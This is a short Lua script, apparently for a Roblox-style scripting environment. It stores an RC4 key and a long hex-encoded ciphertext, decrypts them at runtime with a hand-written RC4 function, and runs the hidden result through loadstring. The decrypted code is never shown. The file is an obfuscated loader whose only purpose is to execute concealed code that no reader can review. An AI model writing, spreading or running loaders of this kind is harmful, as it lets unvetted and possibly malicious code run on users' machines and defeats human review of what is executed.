--[[ ⚓ El Capitan on top ]]
local k="aa20c05ff144d5e8000310fd3ea7d390265a08425c8428fc6c17b05c54962211"
local d="efcee76db94422d4e18a873d48c46dc31316be83570d173ddd242851f9ce3c57bedf764213b88ba9a377e7a17707ca643e89bd773e6f0d1667abd969aa079cbfc979065a4f7d93c67b75e2d1864279b950181532b871173ac0bf4bacfc6da60f32d3d48e7122a16cb2b227eedadef44bc76d2689939f150de6643325dcf28d570779c7fe5bcb916af9924e6111090f36c1efbb37f8c0136eb4f663694a2566c5541fee56026e9652c9ba441f2a14e332cf1318e9c6d37fd3c13e16c3e2632c9ea58008ad69d4ebde0a3afec6019fe8b2d8880eaec975778295690d7663c26c081c2ff4ba623ba9189ddcae186225a229350bd698ec8e098676eafe1aa1454f7784c50fa3287a59da06569eba577ff62b59bacb52eb71ee62301be0ddf92e9147a63ce28b5eb72f3055ef4219947da5c4b2d90de01395be18d9460b260fe6fb5bb4fa12eeb98fd6fe2ca7d8e3a6f5aa3b89c94114a33eed0b2f474927929b9df37d616d229c88fea77d9530d7cd4f32feb3a8ce75e19b5e7be6f26bc53bf72bf53ee6c36f329cf99d054bb0"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
